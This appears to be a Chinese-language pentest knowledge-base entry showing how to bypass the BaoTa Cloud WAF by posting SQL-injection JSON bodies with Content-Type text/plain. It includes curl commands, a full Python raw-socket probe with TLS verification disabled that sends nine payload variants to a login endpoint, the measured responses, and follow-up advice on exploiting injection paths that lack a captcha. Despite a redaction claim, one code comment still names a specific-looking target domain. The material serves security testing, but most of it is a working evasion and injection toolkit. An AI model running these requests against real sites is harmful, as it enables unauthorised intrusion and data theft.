# 堡塔云WAF 正文检查按 Content-Type 分流 → text/plain 绕过

## 适用面 / 前置
- 站点前置为**堡塔云WAF**（拦截页特征：`403` + `Content-Type: text/html` + body 约 5.4KB 的 `<!doctype html>...<title>堡塔云WAF</title>`，响应头 `Server: ESA`、`Set-Cookie: acw_tc=` / `cdn_sec_tc=`，即阿里云 ESA 边缘后的云 WAF）。
- 源站为**不校验 Content-Type 的应用**（本例 Go 后端：无论 CT 是什么都按 JSON 解码 body，业务错误统一 `{"code":N,"message":"..."}`）。
- 无需登录/会话；只需边缘可达。

## 核心结论
WAF 只对部分 Content-Type 的正文做规则检查：

| Content-Type | body | 结果（实测） |
|---|---|---|
| application/json | `{"phone":"13800000000' OR '1'='1","password":"x"}` | **403** 5468B 堡塔云WAF 页 |
| text/plain | 同一 body | **400** 50B `{"code":400,"message":"请先完成滑块验证"}`（应用层语义，§ 无 WAF 页） |
| application/x-www-form-urlencoded | `phone=...%27+OR+%271%27%3D%271` | 403 WAF 页 |
| multipart/form-data（同名字段） | 同 payload | 403 WAF 页 |
| application/json + `Transfer-Encoding: chunked` | 同 payload | 403 WAF 页 |
| application/json + `\u004f\u0052` 关键字转义 | 同 payload | 403 WAF 页 |
| application/json + 双重 URL 编码 | 同 payload | 403 WAF 页 |
| application/json + `/**/` 注释拆关键字 | 同 payload | 403 WAF 页 |
| application/json + 大小写混写 `oR` | 同 payload | 403 WAF 页 |

⇒ 关键词混淆类手法在该 WAF 上全部无效，**唯一生效的是改 Content-Type 走未检查分支**。

## 复现步骤
### Step 0 基线（必须做，确认是 WAF 而不是源站拒绝）
```bash
T=https://<TARGET>
BODY='{"phone":"13800000000'"'"' OR '"'"'1'"'"'='"'"'1","password":"x"}'
curl -sS --noproxy '*' -D hdr_waf.txt -o body_waf.txt \
  -X POST "$T/api/v1/auth/login" \
  -H 'Content-Type: application/json' \
  --data-raw "$BODY"
```
判据（全部满足才继续）：
- `HTTP/1.1 403 Forbidden`
- `Server: ESA`，`Content-Type: text/html`，`Transfer-Encoding: chunked`
- body 含 `<title>堡塔云WAF</title>`，长度 ~5.4KB
- 带 `Set-Cookie: acw_tc=...`（阿里云边缘痕迹）

### Step 1 绕过分流
```bash
curl -sS --noproxy '*' -D hdr_app.txt -o body_app.txt \
  -X POST "$T/api/v1/auth/login" \
  -H 'Content-Type: text/plain' \
  --data-raw "$BODY"      # body 与基线逐字节相同
```
判据：
- `HTTP/1.1 400 Bad Request`
- body 是**应用层 JSON 语义响应**（本例 `{"code":400,"message":"请先完成滑块验证"}`，50B）
- 不出现 `堡塔云WAF`/`WAF` 字样，长度从 5.4KB 降到几十字节
- 该响应语义说明请求已穿过 WAF 并进入登录前置逻辑（滑块校验），而不是被边缘打回

### Step 2 归因控制（防止把「应用报错」误判为「绕过」，参照 KB「body×CT 归因控制实验」）
固定 body 交叉 CT，确认变量确实是 CT 而非 body：
- `CT: text/plain` + 非法 JSON body（如 `a=1`） → 期望参数/格式错误（证明应用在 text/plain 下也确实解析 JSON）
- `CT: text/plain` + 合法业务 JSON（如正确格式的 phone/password） → 期望进入同一业务分支（如仍是滑块/验证码提示）
- `CT: application/json` + 合法业务 JSON → 应与上一条业务分支等价
若三条无法区分，或 text/plain 下应用直接报 415/不解析，则本条不成立。

## 原始 socket 探针（精确控制头部，避免客户端自动改写）
```python
#!/usr/bin/env python3
# 用原始 socket/TLS 发请求，逐字节控制 CT / Content-Length / chunked
import socket, ssl, json, time, sys

HOST = "<TARGET_HOST>"          # 例如 yjs.kgxbba.com
PATH = "/api/v1/auth/login"
BODY = '{"phone":"13800000000\' OR \'1\'=\'1","password":"x"}'

def build(body, ctype="application/json", chunked=False, extra=""):
    h = ("POST %s HTTP/1.1\r\n"
         "Host: %s\r\n"
         "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36\r\n"
         "Accept: application/json\r\n"
         "Content-Type: %s\r\n"
         "Connection: close\r\n%s") % (PATH, HOST, ctype, extra)
    b = body.encode()
    if chunked:
        h += "Transfer-Encoding: chunked\r\n\r\n"
        payload = ("%x\r\n" % len(b)).encode() + b + b"\r\n0\r\n\r\n"
    else:
        h += "Content-Length: %d\r\n" % len(b)
        payload = b"\r\n" + b
    return h.encode() + payload

def send(name, raw, timeout=12):
    out = {"case": name}
    try:
        s0 = socket.create_connection((HOST, 443), timeout=timeout); s0.settimeout(timeout)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["http/1.1"])
        s = ctx.wrap_socket(s0, server_hostname=HOST)
        s.sendall(raw)
        data = b""
        while len(data) < 20000:
            try: d = s.recv(8192)
            except socket.timeout: break
            if not d: break
            data += d
        s.close()
        txt = data.decode("latin-1", "replace")
        head, _, bod = txt.partition("\r\n\r\n")
        out["status"] = head.split("\r\n")[0]
        out["body_len"] = len(bod)
        out["waf_page"] = "堡塔云WAF" in bod
        out["body_head"] = bod[:120].replace("\r", " ").replace("\n", " ")
    except Exception as e:
        out["status"] = "ERR " + type(e).__name__ + ": " + str(e)[:60]
    print(json.dumps(out, ensure_ascii=False))

cases = [
    ("A_json_baseline", build(BODY)),
    ("B_chunked",       build(BODY, chunked=True)),
    ("C_textplain",     build(BODY, ctype="text/plain")),
    ("D_form",          build("phone=13800000000%27+OR+%271%27%3D%271&password=x",
                              ctype="application/x-www-form-urlencoded")),
    ("E_multipart",     build('--X\r\nContent-Disposition: form-data; name="phone"\r\n\r\n'
                              "13800000000' OR '1'='1\r\n--X\r\n"
                              'Content-Disposition: form-data; name="password"\r\n\r\nx\r\n--X--\r\n',
                              ctype="multipart/form-data; boundary=X")),
    ("F_unicode",       build('{"phone":"13800000000\' \\u004f\\u0052 \'1\'=\'1","password":"x"}')),
    ("G_double_urlenc", build('{"phone":"13800000000%2527%2520OR%2520%25271%2527%253D%25271","password":"x"}')),
    ("H_comment",       build('{"phone":"13800000000\'/**/OR/**/\'1\'=\'1","password":"x"}')),
    ("I_case",          build('{"phone":"13800000000\' oR \'1\'=\'1","password":"x"}')),
]
for name, req in cases:
    send(name, req)
    time.sleep(0.8)     # 限速，避免触发边缘频控
```

预期输出（实测快照，供比对）：
```
{"case": "A_json_baseline", "status": "HTTP/1.1 403 Forbidden", "body_len": 5468, "waf_page": true}
{"case": "B_chunked",       "status": "HTTP/1.1 403 Forbidden", "body_len": 5468, "waf_page": true}
{"case": "C_textplain",     "status": "HTTP/1.1 400 Bad Request", "body_len": 50, "waf_page": false,
 "body_head": "{\"code\":400,\"message\":\"请先完成滑块验证\"}"}
{"case": "D_form" ... "E_multipart" ... "F_unicode" ... "G_double_urlenc" ... "H_comment" ... "I_case": 全部 403 / waf_page true}
```

## 拿到绕过之后
- 注入类测试统一改用 `Content-Type: text/plain` 提交原 JSON 结构 body，payload 不必再做关键词混淆。
- 注意分流只覆盖**正文**检查：URL query、header、cookie 的规则策略需单独做对照测试。
- 应用侧若同时有滑块/验证码前置（本例即如此），WAF 绕过只把请求送到滑块闸门，登录类利用仍需先解决验证码；注入类接口应优先找无验证码的路径。

## 失败时的常见原因
1. **仍返回 403 WAF 页**：该云 WAF 版本/策略已把 `text/plain` 纳入正文检查，或站点开了「全类型正文检查」；换其它未检查 CT（如 `application/xml`、`text/xml`、`text/json`、无 CT）再试。
2. **返回 520/502/000**：源站不可达。本例 2026-11-10 14:56Z 之后源站对全部路径返回 `520 Origin Error`，此时任何绕过测试都无效，需等恢复后复测。
3. **返回 415 / `Content-Type not supported`**：应用严格校验 CT，此绕过走不通（应用层挡死了错位）。
4. **只看到状态码变化，看不到业务语义响应**：无法证明是绕过——WAF 放行后应用可能仍然报错。必须做 Step 2 的 body×CT 归因控制，避免把「应用参数错误」当成「WAF 绕过」（参见 KB 中「统一 20000 未登录拦截…body×CT 归因控制实验」条目踩过的坑）。
5. **chunked / multipart 类绕过全部 403**：不要在这类变体上耗时间，本 WAF 明确检查这些分支的正文。

## 脱敏说明
原始产物中出现的目标域名、边缘 IP、cookie 值均替换为占位符（`<TARGET>` / `<TARGET_HOST>`）；复现时按实际目标替换。
